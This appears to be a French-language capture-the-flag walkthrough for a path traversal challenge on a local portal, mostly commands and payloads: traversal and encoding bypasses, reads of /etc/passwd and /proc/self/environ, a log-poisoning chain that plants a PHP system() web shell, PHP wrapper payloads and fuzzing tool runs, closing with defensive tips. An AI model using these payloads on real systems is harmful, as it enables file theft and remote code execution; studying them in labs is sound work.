# Local File Inclusion (LFI) / Path Traversal

Challenge cible : **http://localhost:5004/** (portail doc). Paramètre `?page=` lu directement sur le disque, sans validation.

## Comment ça marche

Le serveur fait l'équivalent de :

```python
open("/app/pages/" + page)
```

Si tu mets `../../etc/passwd` dans `page`, le chemin final remonte hors de `/app/pages/`. `..` = "dossier parent" en Unix comme en Windows.

## 1. Confirmer la vulnérabilité

```
http://localhost:5004/?page=accueil.txt      (normal)
http://localhost:5004/?page=../app.py         (sort du dossier pages)
```

```bash
curl -s "http://localhost:5004/?page=../app.py"
```

## 2. Remonter jusqu'au flag

Le flag est dans `/app/secret/flag.txt`, et `pages/` est dans `/app/pages/`. Un seul `../` suffit :

```bash
curl -s "http://localhost:5004/?page=../secret/flag.txt"
```

Si un filtre bloque `../` littéral, variantes classiques :

```
..%2f..%2fsecret/flag.txt          # URL-encodé
....//....//secret/flag.txt        # double les points (contourne un remplacement naïf de "../")
..\/..\/secret/flag.txt
%2e%2e%2f%2e%2e%2fsecret%2fflag.txt
..%252f..%252fsecret/flag.txt      # double encodage
```

## 3. Cas classiques en dehors de ce challenge (connaissances générales)

Fichiers système souvent ciblés :

```
/etc/passwd
/etc/hosts
C:\Windows\win.ini
/proc/self/environ                 # peut contenir des secrets en variables d'env
/var/log/apache2/access.log        # utile pour LFI -> RCE (log poisoning)
```

**LFI vers RCE (log poisoning)**, principe général :

```bash
# 1. injecter du code PHP dans un log via le User-Agent
curl -s "http://CIBLE/" -A "<?php system(\$_GET['c']); ?>"
# 2. inclure le log pour l'exécuter
curl -s "http://CIBLE/?page=../../../var/log/apache2/access.log&c=id"
```

(Ce challenge n'a pas d'interpréteur PHP ni de logs inclus — c'est pour la culture générale, pas applicable ici tel quel.)

## 4. Wrappers PHP utiles (si la cible est en PHP, pas ce challenge)

```
php://filter/convert.base64-encode/resource=index.php   # lire le code source en base64
php://input                                              # injecter du contenu via le corps POST
data://text/plain,<?php system('id');?>                  # si allow_url_include=On
```

## 5. Outils

```bash
# ffuf pour fuzzer les niveaux de traversal et les fichiers cibles
ffuf -u "http://localhost:5004/?page=FUZZ" -w /usr/share/wordlists/traversal.txt

# LFISuite / dotdotpwn pour automatiser
dotdotpwn -m http -h localhost -p 5004 -k "root:"
```

## À retenir pour se défendre

- Ne jamais construire un chemin fichier à partir d'une entrée utilisateur brute.
- Normaliser (`os.path.realpath`) puis vérifier que le résultat reste **sous** le dossier autorisé.
- Préférer une liste blanche de noms de fichiers autorisés plutôt qu'un filtrage de `../`.
